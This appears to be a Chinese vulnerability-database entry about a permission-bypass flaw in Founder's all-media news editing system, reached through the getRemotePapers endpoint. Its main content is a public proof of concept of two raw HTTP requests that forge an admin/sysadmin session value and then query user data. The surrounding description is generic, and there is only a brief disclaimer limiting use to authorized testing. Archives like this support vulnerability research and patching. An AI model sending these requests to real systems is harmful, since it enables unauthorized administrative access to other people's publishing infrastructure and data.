---
title: 方正畅享全媒体采编系统 getRemotePapers 权限绕过漏洞
cve: ''
severity: 高危
type: 逻辑漏洞
vendor: 方正
product: 方正畅享全媒体采编系统
published: '2024-11-13'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/00b349ad-4401-4ce1-8117-07e5b57f7547
biupoc_url: https://poc.biu.life/ti/GwjMF2-5U3Yzpe7aIqnIA3aT9pvBp0cIZC3uga-jC0qDdPM1B2pPvEvhhLqzmQopb__fsrqgJDKD_YifXVhHSCexfzFU09hml285IlwrocSoybqVL1UfFfKt_aHZJxs
references: []
---

# 方正畅享全媒体采编系统 getRemotePapers 权限绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GwjMF2-5U3Yzpe7aIqnIA3aT9pvBp0cIZC3uga-jC0qDdPM1B2pPvEvhhLqzmQopb__fsrqgJDKD_YifXVhHSCexfzFU09hml285IlwrocSoybqVL1UfFfKt_aHZJxs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：逻辑漏洞
- **影响产品**：方正畅享全媒体采编系统
- **收录日期**：2024-11-13
- **PoC 状态**：Public

## 描述

逻辑漏洞是指应用程序中存在的安全缺陷，它允许未经授权的用户通过非正常途径访问或操作系统资源，导致敏感信息泄露、数据篡改、服务中断等安全问题。这类漏洞通常是由于程序设计不当、权限控制不严、输入验证不足或业务逻辑错误引起的。

## PoC

```http
POST /newsedit/api/stub/getRemotePapers.do?siteCode=1 HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 86
Session_SysUser=1%2C127.0.0.1%2C1%2C1%2C1%2Cadmin%2Csysadmin%2Clocalhost

POST /newsedit/newsedit/userSearch/getUser.do HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 192
UUID=adminUser&Session_ProcParam=a=1,a=0,a=1,a=1,a=-9999,a=sysadmin,a=0,a=admin,a=2024-06-11 11:11:11:000,a=1,a=1&DocIDs=1&DocLibID=1
```

独立文件：[`pocs/2024/2024_方正畅享全媒体采编系统-getremotepapers-权限绕过漏洞.http`](../../pocs/2024/2024_方正畅享全媒体采编系统-getremotepapers-权限绕过漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/00b349ad-4401-4ce1-8117-07e5b57f7547
- 无
